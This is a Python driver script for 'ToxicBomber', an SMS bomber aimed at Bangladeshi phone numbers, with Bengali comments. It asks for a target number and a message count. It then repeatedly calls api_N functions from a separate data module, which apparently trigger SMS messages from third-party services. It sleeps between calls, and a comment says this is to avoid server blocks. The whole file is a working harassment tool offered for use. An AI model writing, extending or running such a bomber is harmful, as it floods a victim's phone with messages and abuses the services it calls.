#########################################
# ToxicBomber (Updated)
# A Bangladeshi SMS Bomber Tool
# Author: ToxicNoob Inc.
# Edited for: Custom Integration
#########################################

import time
import requests
import sys
import os
import shutil
import json

# স্ক্রিন সাইজ নির্ধারণ
columns = shutil.get_terminal_size().columns

def psb(z, end="\n"):
    for e in z + end:
        sys.stdout.write(e)
        sys.stdout.flush()
        time.sleep(0.01)

# লোগো ডিজাইন
def logo():
    os.system("clear")
    print("\033[94m┌────────────────────────────────────────┐".center(columns+5))
    print("\033[94m│     \033[92m▀▛▘     ▗    ▛▀▖       ▌        \033[94m   │".center(columns+15))
    print("\033[94m│     \033[92m ▌▞▀▖▚▗▘▄ ▞▀▖▙▄▘▞▀▖▛▚▀▖▛▀▖▞▀▖▙▀▖\033[94m   │".center(columns+15))
    print("\033[94m│     \033[92m ▌▌ ▌▗▚ ▐ ▌ ▖▌ ▌▌ ▌▌▐ ▌▌ ▌▛▀ ▌  \033[94m   │".center(columns+15))
    print("\033[94m│     \033[92m ▘▝▀ ▘ ▘▀▘▝▀ ▀▀ ▝▀ ▘▝ ▘▀▀ ▝▀▘▘  \033[94m   │".center(columns+15))
    print("\033[94m└────────────────────────────────────────┘".center(columns+5))

# ব্যানার ইনফরমেশন
def banner(number, amount):
    print("\033[95m-" * (columns))
    print(f"\033[92mTarget  : \033[37m0{number}".center(columns + 10))
    print(f"\033[92mAmount  : \033[37m{amount}".center(columns + 10))
    print("\033[92mProcess : \033[37mStarted via System API".center(columns + 10))
    print("\033[92mNote    : \033[37mPress Ctrl + C To Stop".center(columns + 10))
    print("\033[95m-" * (columns))
    print("\n")

def check_sent(sent, amount, number):
    current_time = time.strftime("%I:%M:%S")
    print(f"\r\033[92m    [\033[94m {current_time} \033[92m] Message Sent : \033[94m[\033[37m{sent}\033[94m]", end="")
    
    if sent >= amount:
        psb("\n\n\033[92m    [\033[37m*\033[92m] Bombing Finished!")
        psb(f"\033[92m    [\033[37m*\033[92m] Target : \033[37m0{number}")
        print("\033[92m[\033[93m★\033[92m] Thanks For Using This Tool \033[92m[\033[93m★\033[92m]".center(columns + 30))
        return True
    return False

def main():
    logo()
    
    # এপিআই ডাটা লোড করা
    try:
        from more.data import RUNNABLE_ITEMS
        import more.data as api_data
    except ImportError:
        print("\n\033[91m [!] Error: 'more/data.py' ফাইলটি খুঁজে পাওয়া যায়নি।")
        return

    # ইনপুট গ্রহণ
    number = input("\n    \033[92m[\033[37m*\033[92m] \033[37mEnter Target (Without +88):> ")
    if len(number) > 10:
        number = number[-10:]
    
    amount = input("    \033[92m[\033[37m*\033[92m] \033[37mEnter Amount:> ")
    try:
        amount = int(amount)
    except:
        amount = 10

    logo()
    banner(number, amount)

    sent = 0
    items = RUNNABLE_ITEMS
    all_funcs = vars(api_data)

    # বোম্বিং লুপ
    while sent < amount:
        for i in range(1, items + 1):
            if sent >= amount: break
            
            func_name = f"api_{i}"
            if func_name in all_funcs:
                try:
                    # সিস্টেম সার্ভিস কল করা
                    if all_funcs[func_name](number):
                        sent += 1
                        if check_sent(sent, amount, number):
                            break
                except:
                    pass
            
            # সার্ভার ব্লক এড়াতে ২ সেকেন্ড বিরতি
            time.sleep(2)
        
        if sent >= amount: break

if __name__ == "__main__":
    # পাইথন ভার্সন চেক
    if sys.version_info.major == 3 and sys.version_info.minor >= 10:
        main()
    else:
        print("\n\033[91m[!] Please use Python 3.10 or higher!")
